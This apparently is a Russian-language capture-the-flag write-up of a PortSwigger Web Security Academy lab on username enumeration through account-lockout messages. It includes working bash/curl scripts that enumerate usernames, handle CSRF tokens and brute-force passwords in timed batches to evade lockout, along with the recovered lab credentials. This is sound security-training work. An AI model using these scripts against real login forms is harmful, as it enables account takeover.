# Authentication — Username Enumeration via Account Lock

**Platform:** PortSwigger WSA | **Category:** Web / Authentication | **Difficulty:** Practitioner | **Date:** 2026-05-17 | **Status:** ✅

---

## Target
- **Host:** `0ae300cb0461a77181f7edf8005700c9.web-security-academy.net`
- **Уязвимость:** Аккаунт блокируется после нескольких неудачных попыток — это само по себе раскрывает валидный username

---

## Суть

Сервер блокирует аккаунт после 5 неверных попыток. Для несуществующего username ответ всегда одинаковый, а для существующего — появляется сообщение о блокировке. Это позволяет энумерировать username без разницы в тексте ошибки — достаточно попробовать каждый username 5 раз.

---

## Разведка

- `POST /login` — форма с CSRF
- Несуществующий username × 5 → всегда `Invalid username or password`
- Валидный username × 5 → `You have made too many incorrect login attempts`
- Блокировка снимается через ~1 минуту

### Интересные эндпоинты
| Endpoint | Method | Описание |
|----------|--------|----------|
| `/login` | POST | Уязвимая форма |

---

## Эксплуатация

### Шаги
1. Для каждого username из wordlist — отправляем 5 попыток с неверным паролем
2. При появлении "locked" / "too many attempts" — нашли валидный username (`puppet`)
3. Ждём 1 мин, брутфорсим пароль батчами по 4 попытки (с паузой между батчами)
4. При HTTP 302 — пароль найден

### Итоговый пейлоад
```bash
LAB="https://<lab>.web-security-academy.net"

# Шаг 1: энумерация username
while IFS= read -r username; do
  for i in 1 2 3 4 5; do
    CSRF=$(curl -s -c c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
    RESP=$(curl -s -c c.txt -b c.txt -X POST "$LAB/login" \
      -d "username=${username}&password=wrong&csrf=${CSRF}")
    if echo "$RESP" | grep -qi "locked\|too many"; then
      echo "VALID USER: $username"; exit 0
    fi
  done
done < usernames.txt

# Шаг 2: брутфорс пароля (батчи по 4 + пауза)
i=0
while IFS= read -r pass; do
  CSRF=$(curl -s -c c.txt "$LAB/login" | grep -oP '(?<=name="csrf" value=")[^"]+')
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -c c.txt -b c.txt -X POST "$LAB/login" \
    -d "username=puppet&password=${pass}&csrf=${CSRF}")
  [ "$CODE" = "302" ] && echo "PASS: $pass" && break
  i=$((i+1))
  [ $((i % 4)) -eq 0 ] && sleep 65
done < passwords.txt
```

---

## Лут

| Что | Значение |
|-----|----------|
| Username | `puppet` |
| Password | `matrix` |

---

## Вывод

- Account lockout — двойная уязвимость: и side-channel для энумерации, и DoS вектор
- Брутфорс с паузами обходит блокировку: 4 попытки → sleep 65s → повторить
- Проверять HTTP code (302 = успех), а не текст ответа

---

## Пейлоады на будущее

```bash
# Энумерация через account lock (5 попыток на username)
for user in $(cat users.txt); do
  for i in 1 2 3 4 5; do login $user wrong; done
  check_response_for "locked"
done

# Брутфорс с обходом lockout (4 попытки + 65s пауза)
i=0; for pass in $(cat passwords.txt); do
  code=$(login puppet $pass)
  [ $code = 302 ] && echo "FOUND: $pass" && break
  ((i++)); [ $((i%4)) -eq 0 ] && sleep 65
done
```

---

## References
- https://portswigger.net/web-security/authentication/password-based
